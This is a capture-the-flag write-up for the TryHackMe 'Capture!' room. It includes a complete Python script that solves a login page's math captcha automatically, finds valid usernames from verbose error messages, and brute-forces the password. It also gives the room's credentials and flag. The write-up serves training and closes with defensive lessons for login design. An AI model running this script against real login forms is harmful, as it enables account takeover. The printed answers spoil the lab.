# TryHackMe — Capture!

> SecureSolaCoders built their own login rate-limiter instead of a WAF. It's a math captcha — and once you see how it works, it's a scripting problem, not a wall.

## Overview

A single login form at `/login` plus two wordlists in the task files: `usernames.txt` (877) and `passwords.txt` (1567). The brief brags that they replaced their old login with a home-grown rate limiter. The goal is `flag.txt`, reached by logging in with the right credentials.

Two things make this more than a plain Hydra run:
1. a **captcha** that gates every login attempt, and
2. a **username-enumeration oracle** that cuts a 1.3M-combo brute down to ~900 + ~1600.

---

## Recon

The form posts to `/login` (the root `/` only serves GET — POSTing there returns `405`). Werkzeug/Flask backend. After a few bad attempts the page shows:

```
Too many bad login attempts!
Captcha enabled
344 * 46 = ?
[captcha input]
...
Error: Invalid captcha
```

So the "rate limiter" is a **math captcha**. Submitting login without solving it just returns `Invalid captcha`. Key observations from probing:

- **No session cookie** is set (`Set-Cookie` absent).
- `GET /login` carries **no** captcha; the captcha only appears in a **POST response**.
- Therefore the captcha is tracked **by IP, statelessly, and it chains**: each POST's response contains the captcha you must answer in the *next* POST.

That last point is the whole trick: a single global captcha chain per source IP means the attack must be **single-threaded** — parallel requests race the chain and every answer comes back `Invalid captcha`.

### The enumeration oracle

With the captcha solved, the login error distinguishes users:

- invalid user → `The user 'rodney' does not exist`
- valid user → `Invalid password for user 'natalie'`

So enumerate valid users first, then brute only that user's password.

---

## Exploit

A single-threaded script that chains the captcha, enumerates the user, then brutes the password. Solving the captcha is just a regex + arithmetic:

```python
import requests, re, sys, html as H
URL = f"http://{sys.argv[1]}/login"
OP  = {'+':lambda a,b:a+b, '-':lambda a,b:a-b, '*':lambda a,b:a*b}

def solve(h):
    m = re.search(r'(\d+)\s*([-+*])\s*(\d+)\s*=\s*\?', h)
    return OP[m.group(2)](int(m.group(1)), int(m.group(3))) if m else ""

s = requests.Session()
def chain(user, pw, prev):
    """Answer the captcha from the previous response; retry if the chain slips."""
    html = prev
    for _ in range(6):
        r = s.post(URL, data={"username":user,"password":pw,"captcha":str(solve(html))},
                   allow_redirects=False)
        html = r.text
        if "Invalid captcha" not in html:
            return r, html
    return r, html

# prime the chain
html = s.post(URL, data={"username":"x","password":"x","captcha":"0"}).text

# Phase 1: find a user that does NOT say "does not exist"
users = [u.strip() for u in open("usernames.txt")]
valid = None
for u in users:
    r, html = chain(u, "dummyWrong!", html)
    if "does not exist" not in html:
        valid = u; break

# Phase 2: brute that user's password
for pw in (p.strip() for p in open("passwords.txt")):
    r, html = chain(valid, pw, html)
    if "Invalid password" not in html and "does not exist" not in html:
        print(f"SUCCESS -> {valid}:{pw}")
        open("capture_success.html","w").write(html)
        break
```

```bash
python3 capture.py <target-ip>
# VALID USER: 'natalie'  (Invalid password)
# SUCCESS -> natalie:sk8board
```

Log in as `natalie:sk8board` and the page shows `Flag.txt`.

---

## Answers

| Question | Answer |
|---|---|
| Valid credentials | `natalie:sk8board` |
| flag.txt | `7df2eabce36f02ca8ed7f237f77ea416` |

---

## Dead ends (worth the lesson)

- **Threaded brute.** 25 threads blew through the list fast but returned nonstop `Invalid captcha`, because every thread shares and corrupts the one IP-global captcha chain. Single-threaded is mandatory here.
- **GET a fresh captcha before each POST.** Fails — `GET /login` has no captcha; the captcha only comes back in a POST response, so you must chain from the previous POST.

---

## Takeaways

1. **Roll-your-own rate limiting usually isn't.** A deterministic math captcha with no secret and no session is just an extra scriptable field. Real anti-automation needs rate limits per account, lockouts, and unpredictable challenges — ideally a vetted library, not a hand-rolled one.
2. **Verbose auth errors are an oracle.** "User does not exist" vs "Invalid password" turns an N×M brute into N+M. Login forms should return one generic failure for both.
3. **Understand the state model before you parallelize.** The captcha being IP-global and chained is exactly why the fast, obvious approach (threads) was the wrong one — matching your tooling to the server's state model mattered more than raw speed.

---

**Platform:** TryHackMe — [S0uls](https://tryhackme.com/p/S0uls)
**Lab:** Authorized training environment only.
